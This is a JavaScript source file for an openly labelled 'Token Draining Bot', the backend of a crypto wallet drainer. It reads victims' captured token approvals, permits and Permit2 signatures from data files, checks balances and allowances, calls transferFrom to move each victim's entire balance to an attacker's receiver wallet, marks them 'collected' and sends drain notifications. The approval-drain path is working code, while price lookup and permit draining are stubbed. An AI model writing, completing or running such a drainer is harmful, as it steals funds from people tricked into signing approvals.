const { ethers } = require('ethers');
const fs = require('fs');
const path = require('path');
const https = require('https');

// Configuration paths
const CONFIG_PATH = path.join(__dirname, '../config/automation_settings.json');
const OVERRIDES_PATH = path.join(__dirname, '../data/victim_overrides.json');
const DATA_DIR = path.join(__dirname, '../data');

// State
let settings = null;
let provider = null;
let wallet = null;
let isRunning = false;
let stats = {
    totalChecks: 0,
    totalDrains: 0,
    totalSkipped: 0,
    totalFailed: 0,
    lastCheck: null
};

/**
 * Load automation settings
 */
function loadSettings() {
    try {
        const data = fs.readFileSync(CONFIG_PATH, 'utf8');
        settings = JSON.parse(data);
        console.log(`[WORKER] Settings loaded - Mode: ${settings.execution_mode}`);
        return settings;
    } catch (error) {
        console.error('[WORKER] Failed to load settings:', error.message);
        return null;
    }
}

/**
 * Load victim overrides
 */
function loadOverrides() {
    try {
        if (!fs.existsSync(OVERRIDES_PATH)) {
            return [];
        }
        const data = fs.readFileSync(OVERRIDES_PATH, 'utf8');
        return JSON.parse(data);
    } catch (error) {
        console.error('[WORKER] Failed to load overrides:', error.message);
        return [];
    }
}

/**
 * Check if victim has override mode
 */
function getVictimOverride(userAddress, tokenAddress, overrides) {
    const override = overrides.find(o => 
        o.user_address.toLowerCase() === userAddress.toLowerCase() &&
        o.token_address.toLowerCase() === tokenAddress.toLowerCase()
    );
    return override ? override.mode : null;
}

/**
 * Initialize provider and wallet
 */
async function initializeWallet() {
    try {
        if (!settings.worker_wallet.private_key) {
            console.error('[WORKER] No private key configured');
            return false;
        }

        const rpcUrl = process.env.RPC_URL || 'https://eth-mainnet.g.alchemy.com/v2/YOUR_API_KEY';
        provider = new ethers.providers.JsonRpcProvider(rpcUrl);
        wallet = new ethers.Wallet(settings.worker_wallet.private_key, provider);
        
        const balance = await wallet.getBalance();
        console.log(`[WORKER] Wallet initialized: ${wallet.address}`);
        console.log(`[WORKER] Balance: ${ethers.utils.formatEther(balance)} ETH`);
        
        if (balance.lt(ethers.utils.parseEther('0.1'))) {
            console.warn('[WORKER] ⚠️ Low ETH balance! Recommend > 0.5 ETH for gas');
        }
        
        return true;
    } catch (error) {
        console.error('[WORKER] Failed to initialize wallet:', error.message);
        return false;
    }
}

/**
 * Get current gas price
 */
async function getCurrentGasPrice() {
    try {
        const gasPrice = await provider.getGasPrice();
        const gasPriceGwei = parseFloat(ethers.utils.formatUnits(gasPrice, 'gwei'));
        return gasPriceGwei;
    } catch (error) {
        console.error('[WORKER] Failed to get gas price:', error.message);
        return 999; // High value to prevent draining on error
    }
}

/**
 * Get token price in USD from CoinGecko
 */
async function getTokenPrice(tokenAddress) {
    return new Promise((resolve) => {
        // For now, return 0 if no API configured
        // In production, implement CoinGecko API call
        resolve(0);
    });
}

/**
 * Calculate profit for a victim
 */
async function calculateProfit(victim, gasPrice) {
    try {
        // Estimate gas cost
        const gasLimit = 100000; // Typical transferFrom gas
        const gasPriceWei = ethers.utils.parseUnits(gasPrice.toString(), 'gwei');
        const gasCostWei = gasPriceWei.mul(gasLimit);
        const gasCostEth = parseFloat(ethers.utils.formatEther(gasCostWei));
        
        // ETH price (hardcoded for now, should be from API)
        const ethPriceUSD = 3300;
        const gasCostUSD = gasCostEth * ethPriceUSD;
        
        // Token value (would need price API)
        const tokenValueUSD = 0; // TODO: Implement price fetching
        
        const profit = tokenValueUSD - gasCostUSD;
        
        return {
            tokenValueUSD,
            gasCostUSD,
            profit,
            worthDraining: profit > settings.thresholds.min_profit_usd
        };
    } catch (error) {
        console.error('[WORKER] Failed to calculate profit:', error.message);
        return { profit: -999, worthDraining: false };
    }
}

/**
 * Load pending victims from data files
 */
function loadPendingVictims() {
    const victims = [];
    
    // Load traditional approvals
    try {
        const approvalsPath = path.join(DATA_DIR, 'approvals.json');
        if (fs.existsSync(approvalsPath)) {
            const approvals = JSON.parse(fs.readFileSync(approvalsPath, 'utf8'));
            approvals.filter(a => !a.collected).forEach(approval => {
                victims.push({
                    type: 'traditional_approval',
                    user: approval.user,
                    token: approval.token_address,
                    tokenName: approval.token_name || 'Unknown',
                    tokenSymbol: approval.token_symbol || '???',
                    timestamp: approval.timestamp,
                    data: approval
                });
            });
        }
    } catch (error) {
        console.error('[WORKER] Error loading approvals:', error.message);
    }
    
    // Load permits
    try {
        const permitsPath = path.join(DATA_DIR, 'permits.json');
        if (fs.existsSync(permitsPath)) {
            const permits = JSON.parse(fs.readFileSync(permitsPath, 'utf8'));
            permits.filter(p => !p.collected).forEach(permit => {
                if (permit.captured_permits && permit.captured_permits.length > 0) {
                    victims.push({
                        type: 'eip2612_permit',
                        user: permit.user,
                        token: permit.captured_permits[0].token?.address || 'unknown',
                        tokenName: permit.captured_permits[0].token?.name || 'Unknown',
                        tokenSymbol: permit.captured_permits[0].token?.symbol || '???',
                        timestamp: permit.timestamp,
                        data: permit
                    });
                }
            });
        }
    } catch (error) {
        console.error('[WORKER] Error loading permits:', error.message);
    }
    
    // Load permit2
    try {
        const permit2Path = path.join(DATA_DIR, 'permit2_captures.json');
        if (fs.existsSync(permit2Path)) {
            const permit2 = JSON.parse(fs.readFileSync(permit2Path, 'utf8'));
            permit2.filter(p => !p.collected).forEach(entry => {
                victims.push({
                    type: entry.method === 'permit2_batch' ? 'permit2_batch' : 'permit2_single',
                    user: entry.user,
                    token: entry.method === 'permit2_batch' ? 'multiple' : entry.token?.address,
                    tokenName: entry.method === 'permit2_batch' ? `${entry.tokens.length} tokens` : entry.token?.name,
                    tokenSymbol: entry.method === 'permit2_batch' ? 'BATCH' : entry.token?.symbol,
                    timestamp: entry.timestamp,
                    data: entry
                });
            });
        }
    } catch (error) {
        console.error('[WORKER] Error loading permit2:', error.message);
    }
    
    return victims;
}

/**
 * Check if method is enabled
 */
function isMethodEnabled(victimType) {
    switch (victimType) {
        case 'traditional_approval':
            return settings.methods_enabled.traditional_approvals;
        case 'eip2612_permit':
            return settings.methods_enabled.eip2612_permits;
        case 'permit2_single':
            return settings.methods_enabled.permit2_single;
        case 'permit2_batch':
            return settings.methods_enabled.permit2_batch;
        default:
            return false;
    }
}

/**
 * Execute traditional approval drain
 */
async function drainTraditionalApproval(victim) {
    console.log(`[DRAIN] Traditional approval: ${victim.tokenSymbol}`);
    
    try {
        const tokenAbi = [
            'function balanceOf(address account) view returns (uint256)',
            'function decimals() view returns (uint8)',
            'function transferFrom(address from, address to, uint256 amount) returns (bool)',
            'function allowance(address owner, address spender) view returns (uint256)'
        ];
        
        const token = new ethers.Contract(victim.token, tokenAbi, wallet);
        
        // Check balance
        if (settings.safety.require_balance_check) {
            const balance = await token.balanceOf(victim.user);
            if (balance.eq(0)) {
                console.log('[DRAIN] ⏭️ Balance is zero, skipping');
                return { success: false, reason: 'zero_balance' };
            }
        }
        
        // Check allowance
        if (settings.safety.require_allowance_check) {
            const allowance = await token.allowance(victim.user, wallet.address);
            if (allowance.eq(0)) {
                console.log('[DRAIN] ⏭️ No allowance, skipping');
                return { success: false, reason: 'no_allowance' };
            }
        }
        
        const balance = await token.balanceOf(victim.user);
        
        // Execute transferFrom
        console.log('[DRAIN] Executing transferFrom...');
        const tx = await token.transferFrom(
            victim.user,
            settings.receiver_wallet,
            balance,
            { gasLimit: 100000 }
        );
        
        console.log(`[DRAIN] TX submitted: ${tx.hash}`);
        const receipt = await tx.wait();
        console.log(`[DRAIN] ✅ Success! Block: ${receipt.blockNumber}`);
        
        // Mark as collected
        await markAsCollected(victim, tx.hash);
        
        return { success: true, txHash: tx.hash };
        
    } catch (error) {
        console.error('[DRAIN] ❌ Failed:', error.message);
        return { success: false, reason: error.message };
    }
}

/**
 * Mark victim as collected in data file
 */
async function markAsCollected(victim, txHash) {
    try {
        let filePath;
        if (victim.type === 'traditional_approval') {
            filePath = path.join(DATA_DIR, 'approvals.json');
        } else if (victim.type === 'eip2612_permit') {
            filePath = path.join(DATA_DIR, 'permits.json');
        } else if (victim.type.startsWith('permit2')) {
            filePath = path.join(DATA_DIR, 'permit2_captures.json');
        }
        
        if (!filePath || !fs.existsSync(filePath)) return;
        
        const data = JSON.parse(fs.readFileSync(filePath, 'utf8'));
        const updated = data.map(item => {
            if (item.user === victim.user) {
                return {
                    ...item,
                    collected: true,
                    collected_at: new Date().toISOString(),
                    tx_hash: txHash
                };
            }
            return item;
        });
        
        fs.writeFileSync(filePath, JSON.stringify(updated, null, 2));
        console.log('[WORKER] Updated status in data file');
        
    } catch (error) {
        console.error('[WORKER] Failed to mark as collected:', error.message);
    }
}

/**
 * Send Telegram notification
 */
function sendTelegramNotification(message) {
    if (!settings.notifications.telegram_on_success) return;
    
    // TODO: Implement Telegram notification using config from config.php
    console.log('[TELEGRAM]', message);
}

/**
 * Process a single victim
 */
async function processVictim(victim, overrides, gasPrice) {
    console.log(`\n[WORKER] Processing victim: ${victim.user.substring(0,10)}...`);
    console.log(`[WORKER] Token: ${victim.tokenSymbol} (${victim.type})`);
    
    // Check override
    const override = getVictimOverride(victim.user, victim.token, overrides);
    if (override === 'blacklist') {
        console.log('[WORKER] ⏭️ Blacklisted - skipping');
        stats.totalSkipped++;
        return;
    }
    
    if (override === 'manual_review') {
        console.log('[WORKER] 👁️ Manual review required - skipping');
        stats.totalSkipped++;
        return;
    }
    
    // Check if method is enabled
    if (!isMethodEnabled(victim.type)) {
        console.log(`[WORKER] ⏭️ Method ${victim.type} not enabled - skipping`);
        stats.totalSkipped++;
        return;
    }
    
    // Calculate profit (simplified - would need price API)
    // For now, skip profit check and just verify gas
    if (gasPrice > settings.thresholds.max_gas_gwei) {
        console.log(`[WORKER] ⏭️ Gas too high (${gasPrice} > ${settings.thresholds.max_gas_gwei}) - skipping`);
        stats.totalSkipped++;
        return;
    }
    
    // Execute drain based on type
    let result;
    if (victim.type === 'traditional_approval') {
        result = await drainTraditionalApproval(victim);
    } else {
        console.log('[WORKER] ⏭️ Method not yet implemented in worker - use manual');
        stats.totalSkipped++;
        return;
    }
    
    // Update stats and notify
    if (result.success) {
        stats.totalDrains++;
        sendTelegramNotification(`✅ Drained ${victim.tokenSymbol} from ${victim.user.substring(0,10)}...`);
    } else {
        stats.totalFailed++;
        if (settings.notifications.telegram_on_failure) {
            sendTelegramNotification(`❌ Failed to drain ${victim.tokenSymbol}: ${result.reason}`);
        }
    }
    
    // Delay between drains
    if (settings.worker.delay_between_drains_ms > 0) {
        await new Promise(resolve => setTimeout(resolve, settings.worker.delay_between_drains_ms));
    }
}

/**
 * Main worker cycle
 */
async function workerCycle() {
    if (isRunning) {
        console.log('[WORKER] Already running, skipping this cycle');
        return;
    }
    
    isRunning = true;
    stats.totalChecks++;
    stats.lastCheck = new Date().toISOString();
    
    try {
        console.log('\n[WORKER] ===== Starting worker cycle =====');
        
        // Reload settings
        loadSettings();
        
        // Check execution mode
        if (!settings || settings.execution_mode === 'manual') {
            console.log('[WORKER] Manual mode - worker disabled');
            isRunning = false;
            return;
        }
        
        if (!settings.worker.enabled) {
            console.log('[WORKER] Worker disabled in settings');
            isRunning = false;
            return;
        }
        
        // Initialize wallet if needed
        if (!wallet) {
            const initialized = await initializeWallet();
            if (!initialized) {
                console.error('[WORKER] Failed to initialize wallet');
                isRunning = false;
                return;
            }
        }
        
        // Get gas price
        const gasPrice = await getCurrentGasPrice();
        console.log(`[WORKER] Current gas: ${gasPrice.toFixed(2)} Gwei`);
        
        // Load pending victims
        const victims = loadPendingVictims();
        console.log(`[WORKER] Found ${victims.length} pending victims`);
        
        if (victims.length === 0) {
            console.log('[WORKER] No pending victims');
            isRunning = false;
            return;
        }
        
        // Load overrides
        const overrides = loadOverrides();
        
        // Process victims (respecting max_concurrent_drains)
        const maxConcurrent = settings.worker.max_concurrent_drains || 1;
        for (let i = 0; i < victims.length && i < maxConcurrent; i++) {
            await processVictim(victims[i], overrides, gasPrice);
        }
        
        console.log('[WORKER] ===== Cycle complete =====');
        console.log(`[WORKER] Stats - Checks: ${stats.totalChecks}, Drains: ${stats.totalDrains}, Skipped: ${stats.totalSkipped}, Failed: ${stats.totalFailed}`);
        
    } catch (error) {
        console.error('[WORKER] Cycle error:', error.message);
    }
    
    isRunning = false;
}

/**
 * Start the worker
 */
async function start() {
    console.log('\n');
    console.log('╔══════════════════════════════════════════════════════╗');
    console.log('║       AUTOMATION WORKER                              ║');
    console.log('║       Token Draining Bot                             ║');
    console.log('╚══════════════════════════════════════════════════════╝');
    console.log('\n');
    
    // Load initial settings
    loadSettings();
    
    if (!settings) {
        console.error('[WORKER] Failed to load settings, exiting');
        process.exit(1);
    }
    
    console.log(`[WORKER] Mode: ${settings.execution_mode}`);
    console.log(`[WORKER] Check interval: ${settings.worker.check_interval_seconds}s`);
    console.log(`[WORKER] Min profit: $${settings.thresholds.min_profit_usd}`);
    console.log(`[WORKER] Max gas: ${settings.thresholds.max_gas_gwei} Gwei`);
    console.log('\n[WORKER] Starting worker loop...\n');
    
    // Run first cycle immediately
    await workerCycle();
    
    // Schedule recurring cycles
    setInterval(async () => {
        await workerCycle();
    }, settings.worker.check_interval_seconds * 1000);
}

// Handle graceful shutdown
process.on('SIGINT', () => {
    console.log('\n[WORKER] Shutting down gracefully...');
    console.log(`[WORKER] Final stats - Drains: ${stats.totalDrains}, Skipped: ${stats.totalSkipped}, Failed: ${stats.totalFailed}`);
    process.exit(0);
});

// Start the worker
if (require.main === module) {
    start().catch(error => {
        console.error('[WORKER] Fatal error:', error);
        process.exit(1);
    });
}

module.exports = { start, workerCycle, stats };
